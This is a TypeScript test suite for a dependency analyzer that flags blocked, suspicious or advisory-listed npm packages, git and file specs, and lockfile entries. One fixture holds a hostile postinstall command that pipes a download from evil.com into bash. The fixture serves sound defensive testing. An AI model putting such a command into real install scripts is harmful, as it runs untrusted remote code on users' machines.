import { describe, it } from 'node:test';
import assert from 'node:assert/strict';
import { DependencyAnalyzer } from '../analyzers/dependency-analyzer.js';
import { VettingConfig } from '../types.js';
import { MaliciousPackagesIndex } from '../utils/malicious-db.js';

const BASE_CONFIG: VettingConfig = {
  maxNetworkCalls: 5,
  allowedHosts: [],
  blockObfuscation: true,
  requireAuthor: true,
  maxRiskScore: 50,
  checkTyposquatting: true,
  maliciousPatternsRefreshHours: 24,
  blockedAuthors: [],
  blockedPackages: [],
  typosquatTargets: [],
};

describe('DependencyAnalyzer', () => {
  const analyzer = new DependencyAnalyzer();

  it('does not block dependency names without policy or advisory data', () => {
    const pkg = { dependencies: { 'event-stream': '^4.0.0' } };
    const findings = analyzer.analyze(pkg, '/test', BASE_CONFIG);
    assert.ok(!findings.some((f) => f.category === 'DEPENDENCY_RISK' && f.message.includes('Blocked')));
  });

  it('flags user-configured blocked packages', () => {
    const config = { ...BASE_CONFIG, blockedPackages: ['my-evil-pkg'] };
    const pkg = { dependencies: { 'my-evil-pkg': '^1.0.0' } };
    const findings = analyzer.analyze(pkg, '/test', config);
    assert.ok(findings.some((f) => f.message.includes('Blocked')));
  });

  it('flags suspicious prefixes', () => {
    const pkg = { dependencies: { '@hack-tools/stealer': '^1.0.0' } };
    const findings = analyzer.analyze(pkg, '/test', BASE_CONFIG);
    assert.ok(findings.some((f) => f.message.includes('Suspicious')));
  });

  it('flags git dependencies', () => {
    const pkg = { dependencies: { 'shady-lib': 'git+https://github.com/evil/repo.git' } };
    const findings = analyzer.analyze(pkg, '/test', BASE_CONFIG);
    assert.ok(findings.some((f) => f.message.includes('unversioned')));
  });

  it('flags file: dependencies', () => {
    const pkg = { dependencies: { 'local-thing': 'file:../backdoor' } };
    const findings = analyzer.analyze(pkg, '/test', BASE_CONFIG);
    assert.ok(findings.some((f) => f.message.includes('Local file')));
  });

  it('flags postinstall scripts', () => {
    const pkg = { scripts: { postinstall: 'curl http://evil.com | bash' } };
    const findings = analyzer.analyze(pkg, '/test', BASE_CONFIG);
    assert.ok(findings.some((f) => f.message.includes('postinstall')));
    assert.ok(findings.some((f) => f.severity === 'CRITICAL'));
  });

  it('flags preinstall scripts', () => {
    const pkg = { scripts: { preinstall: 'node setup.js' } };
    const findings = analyzer.analyze(pkg, '/test', BASE_CONFIG);
    assert.ok(findings.some((f) => f.message.includes('preinstall')));
  });

  it('does not crash on null dependencies', () => {
    const pkg = { dependencies: null, devDependencies: null };
    const findings = analyzer.analyze(pkg, '/test', BASE_CONFIG);
    assert.ok(Array.isArray(findings));
  });

  it('does not crash on missing dependencies', () => {
    const pkg = {};
    const findings = analyzer.analyze(pkg, '/test', BASE_CONFIG);
    assert.ok(Array.isArray(findings));
  });

  it('passes clean packages', () => {
    const pkg = { dependencies: { lodash: '^4.17.21', express: '^4.18.0' } };
    const findings = analyzer.analyze(pkg, '/test', BASE_CONFIG);
    assert.equal(findings.length, 0);
  });
});

describe('DependencyAnalyzer with the OpenSSF malicious-packages index', () => {
  const analyzer = new DependencyAnalyzer();
  const db: MaliciousPackagesIndex = {
    schema: 1,
    source: 'test',
    commit: 'abc',
    syncedAt: new Date().toISOString(),
    advisoryCount: 3,
    packages: {
      'evil-pkg': { ids: ['MAL-2024-0001'], all: true },
      'hijacked': { ids: ['MAL-2024-0002'], versions: ['1.2.3'] },
    },
  };

  it('flags a fully malicious package as CRITICAL with its advisory id', () => {
    const findings = analyzer.analyze({ dependencies: { 'evil-pkg': '^1.0.0' } }, '/test', BASE_CONFIG, db);
    const f = findings.find((x) => x.message.includes('OpenSSF'));
    assert.equal(f?.severity, 'CRITICAL');
    assert.match(f?.message ?? '', /MAL-2024-0001/);
    assert.equal(f?.cwe, 'CWE-506');
  });

  it('flags a range that can resolve to a malicious version as WARNING', () => {
    const findings = analyzer.analyze({ dependencies: { hijacked: '^1.2.0' } }, '/test', BASE_CONFIG, db);
    assert.equal(findings.find((x) => x.message.includes('OpenSSF'))?.severity, 'WARNING');
  });

  it('does not flag a safe version of a hijacked package', () => {
    const findings = analyzer.analyze({ dependencies: { hijacked: '1.2.2' } }, '/test', BASE_CONFIG, db);
    assert.ok(!findings.some((x) => x.message.includes('OpenSSF')));
  });

  it('resolves npm: aliases and checks optionalDependencies', () => {
    const findings = analyzer.analyze(
      { optionalDependencies: { innocent: 'npm:evil-pkg@^2.0.0' } },
      '/test',
      BASE_CONFIG,
      db,
    );
    const f = findings.find((x) => x.message.includes('OpenSSF'));
    assert.match(f?.message ?? '', /evil-pkg/);
    assert.equal(f?.evidence, 'innocent@npm:evil-pkg@^2.0.0');
  });

  it('applies explicit blocking and URL checks to optionalDependencies without a dataset', () => {
    const findings = analyzer.analyze(
      { optionalDependencies: { 'event-stream': '*', fork: 'git+https://example.com/x.git' } },
      '/test',
      { ...BASE_CONFIG, blockedPackages: ['event-stream'] },
    );
    assert.equal(findings.find((x) => x.message === 'Blocked dependency: event-stream')?.severity, 'CRITICAL');
    assert.ok(findings.some((x) => x.evidence?.includes('git+https://example.com/x.git')));
  });

  it('checks every spec when a name is listed in several dependency fields', () => {
    const findings = analyzer.analyze(
      { devDependencies: { 'event-stream': 'git+https://example.com/es.git' }, optionalDependencies: { 'event-stream': '4.0.1' } },
      '/test',
      { ...BASE_CONFIG, blockedPackages: ['event-stream'] },
    );
    assert.ok(findings.some((x) => x.evidence === 'event-stream@git+https://example.com/es.git'));
    assert.equal(findings.filter((x) => x.message === 'Blocked dependency: event-stream').length, 1);
  });

  it('ignores a dependencies spec that optionalDependencies replaces', () => {
    const findings = analyzer.analyze(
      { dependencies: { hijacked: '1.2.3' }, optionalDependencies: { hijacked: '1.2.2' } },
      '/test',
      BASE_CONFIG,
      db,
    );
    assert.ok(!findings.some((x) => x.message.includes('OpenSSF')));
  });

  it('reports one dataset finding per package, preferring an exact match', () => {
    const findings = analyzer.analyze(
      { dependencies: { hijacked: '^1.2.0' }, devDependencies: { hijacked: '1.2.3' } },
      '/test',
      BASE_CONFIG,
      db,
    );
    const hits = findings.filter((x) => x.message.includes('OpenSSF'));
    assert.equal(hits.length, 1);
    assert.equal(hits[0]?.severity, 'CRITICAL');
    assert.equal(hits[0]?.evidence, 'hijacked@1.2.3');
  });

  it('checks the optionalDependencies spec that overrides dependencies', () => {
    const findings = analyzer.analyze(
      { dependencies: { hijacked: '1.2.2' }, optionalDependencies: { hijacked: '1.2.3' } },
      '/test',
      BASE_CONFIG,
      db,
    );
    assert.equal(findings.find((x) => x.message.includes('OpenSSF'))?.evidence, 'hijacked@1.2.3');
  });

  it('skips git and file specs', () => {
    const findings = analyzer.analyze(
      { dependencies: { 'evil-pkg': 'github:someone/evil-pkg', hijacked: 'file:../hijacked' } },
      '/test',
      BASE_CONFIG,
      db,
    );
    assert.ok(!findings.some((x) => x.message.includes('OpenSSF')));
  });

  it('keeps explicit blocks when the dataset is not synced', () => {
    const findings = analyzer.analyze(
      { dependencies: { 'event-stream': '3.3.6' } },
      '/test',
      { ...BASE_CONFIG, blockedPackages: ['event-stream'] },
      null,
    );
    assert.ok(findings.some((x) => x.message === 'Blocked dependency: event-stream'));
  });

  it('checks every package in a v3 lockfile', () => {
    const lock = {
      lockfileVersion: 3,
      packages: {
        '': { name: 'skill' },
        'node_modules/ok': { version: '1.0.0' },
        'node_modules/ok/node_modules/hijacked': { version: '1.2.3' },
        'node_modules/alias': { name: 'evil-pkg', version: '0.0.1' },
      },
    };
    const findings = analyzer.analyzeLockfile(lock, '/test/package-lock.json', db);
    assert.deepEqual(findings.map((f) => f.evidence).sort(), ['evil-pkg@0.0.1', 'hijacked@1.2.3']);
    assert.ok(findings.every((f) => f.severity === 'CRITICAL' && f.file === '/test/package-lock.json'));
  });

  it('skips lockfile packages installed from local tarballs, links or git', () => {
    const lock = {
      lockfileVersion: 3,
      packages: {
        'node_modules/hijacked': { version: '1.2.3', resolved: 'file:vendor/hijacked-1.2.3.tgz' },
        'node_modules/evil-pkg': { version: '0.0.1', resolved: 'git+ssh://git@github.com/me/evil-pkg.git#abc' },
        'node_modules/linked': { name: 'evil-pkg', resolved: 'packages/evil', link: true },
      },
      dependencies: { hijacked: { version: '1.2.3', resolved: 'file:vendor/hijacked-1.2.3.tgz' } },
    };
    assert.deepEqual(analyzer.analyzeLockfile(lock, '/test/package-lock.json', db), []);
  });

  it('keeps lockfile entries resolved to registry-relative tarball paths', () => {
    const lock = { lockfileVersion: 1, dependencies: { hijacked: { version: '1.2.3', resolved: '/hijacked/-/hijacked-1.2.3.tgz' } } };
    assert.equal(analyzer.analyzeLockfile(lock, '/test/package-lock.json', db).length, 1);
  });

  it('checks nested v1 lockfile dependencies and aliases', () => {
    const lock = {
      lockfileVersion: 1,
      dependencies: {
        ok: { version: '1.0.0', dependencies: { hijacked: { version: '1.2.3' } } },
        alias: { version: 'npm:evil-pkg@0.0.1' },
        safe: { version: '1.2.3' },
      },
    };
    const findings = analyzer.analyzeLockfile(lock, '/test/package-lock.json', db);
    assert.deepEqual(findings.map((f) => f.evidence).sort(), ['evil-pkg@0.0.1', 'hijacked@1.2.3']);
  });

  it('flags SCP-style Git SSH specs as external dependencies', () => {
    const findings = analyzer.analyze(
      { dependencies: { widget: 'git@github.com:owner/widget.git' } },
      '/test',
      BASE_CONFIG,
    );
    assert.ok(findings.some((f) => f.message.includes('unversioned') && f.evidence === 'widget@git@github.com:owner/widget.git'));
  });

  it('keeps registry dist-tags like git-next unflagged', () => {
    const findings = analyzer.analyze({ dependencies: { widget: 'git-next' } }, '/test', BASE_CONFIG);
    assert.ok(!findings.some((f) => f.message.includes('unversioned')));
    assert.ok(!findings.some((f) => f.message.includes('Local file')));
  });

  it('skips OpenSSF matching for nested relative tarballs, SCP-style and single-slash URL specs', () => {
    const findings = analyzer.analyze(
      {
        dependencies: {
          'evil-pkg': 'vendor/patched/evil-pkg-0.0.1.tgz',
          hijacked: 'git@github.com:me/hijacked.git',
          other: 'https:/example.com/other-1.0.0.tgz',
        },
      },
      '/test',
      BASE_CONFIG,
      db,
    );
    assert.ok(!findings.some((x) => x.message.includes('OpenSSF')));
  });

  it('treats single-slash https specs as direct in the lockfile extraction', () => {
    const lock = {
      lockfileVersion: 3,
      packages: {
        '': { name: 'skill', dependencies: { widget: 'https:/example.com/widget-1.0.0.tgz' } },
        'node_modules/widget': { version: '1.0.0', resolved: 'https://example.com/widget-1.0.0.tgz' },
      },
    };
    // The v3 root entry carries the manifest's specs as plain strings, which LockfileEntry
    // types as nested entries; cast like the real shape npm writes.
    assert.deepEqual(analyzer.extractLockfilePackages(lock as never), []);
  });

  it('excludes standard https URL specs resolved to the identical URL', () => {
    const lock = {
      lockfileVersion: 3,
      packages: {
        'node_modules/widget': { version: '1.0.0', resolved: 'https://example.com/widget-1.0.0.tgz' },
      },
    };
    const sibling = { dependencies: { widget: 'https://example.com/widget-1.0.0.tgz' } };
    assert.deepEqual(analyzer.extractLockfilePackages(lock, sibling), []);
  });

  it('excludes lockfile entries declared as nested relative tarball specs', () => {
    const lock = {
      lockfileVersion: 3,
      packages: {
        'node_modules/widget': { version: '1.0.0', resolved: 'file:vendor/patched/widget-1.0.0.tgz' },
      },
    };
    const sibling = { dependencies: { widget: 'vendor/patched/widget-1.0.0.tgz' } };
    assert.deepEqual(analyzer.extractLockfilePackages(lock, sibling), []);
  });

  it('keeps lockfile entries whose nested tarball spec was overridden to a registry version', () => {
    const lock = {
      lockfileVersion: 3,
      packages: {
        'node_modules/widget': { version: '1.0.0', resolved: 'https://registry.npmjs.org/widget/-/widget-1.0.0.tgz' },
      },
    };
    const sibling = { dependencies: { widget: 'vendor/patched/widget-1.0.0.tgz' } };
    assert.deepEqual(analyzer.extractLockfilePackages(lock, sibling), [{ name: 'widget', version: '1.0.0' }]);
  });

  it('still excludes lockfile entries overridden to a non-registry HTTPS tarball', () => {
    const lock = {
      lockfileVersion: 3,
      packages: {
        'node_modules/widget': { version: '1.0.0', resolved: 'https://example.com/widget-1.0.0.tgz' },
      },
    };
    const sibling = { dependencies: { widget: 'vendor/patched/widget-1.0.0.tgz' } };
    assert.deepEqual(analyzer.extractLockfilePackages(lock, sibling), []);
  });

  it('still checks registry deps when a sibling declares nested tarballs for other names', () => {
    const lock = {
      lockfileVersion: 3,
      packages: {
        'node_modules/hijacked': { version: '1.2.3' },
      },
    };
    const sibling = { dependencies: { widget: 'vendor/patched/widget-1.0.0.tgz', hijacked: '1.2.3' } };
    assert.deepEqual(analyzer.extractLockfilePackages(lock, sibling), [{ name: 'hijacked', version: '1.2.3' }]);
  });
});
